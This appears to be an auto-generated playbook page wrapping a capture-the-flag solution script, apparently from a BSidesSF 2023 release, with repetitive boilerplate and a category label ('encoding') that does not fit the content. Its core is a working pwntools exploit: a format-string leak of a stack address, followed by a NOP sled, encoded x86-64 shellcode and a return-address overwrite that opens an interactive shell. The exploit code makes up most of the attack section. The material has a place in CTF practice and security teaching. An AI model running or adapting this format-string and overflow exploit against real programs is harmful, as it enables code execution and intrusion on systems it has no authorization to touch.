# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-870181D40BAD8789`
> Repository: BSidesSF/ctf-2023-release
> Original path: files/solution/exploit.py
> Source: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/files/solution/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 2023 Release
**Difficulty:** 

## Description

Setting up the environment Getting the heap address Crafting the payload

## Concept

Setting up the environment Getting the heap address Crafting the payload

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- miscellaneous

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

Setting up the environment Getting the heap address Crafting the payload

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
from pwn import *
import os

#Setting up the environment

context(terminal=['tmux', 'new-window'])

p = gdb.debug('../distfiles/files', 'b main')

context(os="linux", arch="amd64")

#Getting the heap address

payload = b"upload,%p.%p.%p.%p.%p.%p,AAAA"

p.recvuntil("command")
p.sendline(payload)
p.recvuntil("name:")
rip = p.recvuntil("\n").decode('utf-8').split(".")[5].split("\n")[0]
rip = bytes(reversed(bytes.fromhex(rip[2:])))

#Crafting the payload

nopsled = b"\x90"*20

shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xf6\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\x30\xda\xf1"
shellcode += b"\x89\x18\x6f\x98\x9c\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\x5a\xf3\xa9\x10\x72"
shellcode += b"\x6d\xc7\xf6\x31\x84\xfe\x8c\x50\xf8\xd0\x25"
shellcode += b"\x32\xda\xe0\xd5\x67\x6f\x98\x9d\x61\x92\x78"
shellcode += b"\x6f\x72\x7f\xc2\xf6\x1a\x82\xfe\x8c\x72\x6c"
shellcode += b"\xc6\xd4\xcf\x14\x9b\xa8\x40\x60\x9d\xe9\xc6"
shellcode += b"\xb0\xca\xd1\x81\x27\x23\xb3\x52\xb3\x9f\xa6"
shellcode += b"\x6b\x07\x98\xcf\x78\x53\x16\xdb\x4f\x27\x11"
shellcode += b"\x7a\x3f\xdf\xf1\x89\x18\x6f\x98\x9c"

junk = "\x41"*(1025-len(nopsled)-len(shellcode))
payload = bytes("upload,test,", 'utf-8') + nopsled + shellcode + bytes(junk, 'utf-8') + rip

#Buffer Overflow

p.recvuntil("command")
p.sendline(payload)
p.recvuntil(": test")
p.recvuntil("command")
p.sendline("download,test")
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `BSidesSF/ctf-2023-release`
- Path: `files/solution/exploit.py`
- Commit: `d70810417443c014be4496ece97787db2d75e7ee`
- URL: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/files/solution/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
